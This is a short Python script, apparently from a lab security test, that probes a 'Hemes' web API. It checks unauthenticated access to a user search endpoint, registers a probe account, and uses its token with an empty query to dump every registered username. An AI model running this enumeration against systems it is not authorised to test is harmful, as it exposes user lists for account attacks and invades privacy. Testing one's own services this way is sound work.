import os
import sys
import json
import urllib.request
import urllib.error

TARGET = sys.argv[1] if len(sys.argv) > 1 else os.getenv("TARGET_IP", "127.0.0.1")
PORT = os.getenv("BACKEND_PORT", "8000")
BASE = f"http://{TARGET}:{PORT}/api"

def req(path, method="GET", payload=None, token=None):
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    data = json.dumps(payload).encode() if payload else None
    r = urllib.request.Request(f"{BASE}{path}", data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(r, timeout=3) as resp:
            return resp.status, json.loads(resp.read().decode())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read().decode())

print(f"[*] Enumerating Hemes API at {BASE} ...")
status, body = req("/health")
print(f"[1] /health -> HTTP {status}: {body}")

# Test unauthenticated access to friend search directory
status, body = req("/users/search?q=a")
print(f"[2] Unauthenticated /users/search -> HTTP {status}: {body}")

# Register a temporary lab probe user and enumerate all registered usernames on the LAN
probe_user = "lab_probe_01"
status, reg = req("/auth/register", "POST", {"username": probe_user, "password": "Password123"})
if status in (200, 201):
    token = reg["token"]
    status, users = req("/users/search?q=", token=token)
    print(f"[3] Wildcard directory dump (?q=) -> HTTP {status}: Found {len(users)} users -> {users}")
else:
    print(f"[3] Probe user registration returned HTTP {status}: {reg}")
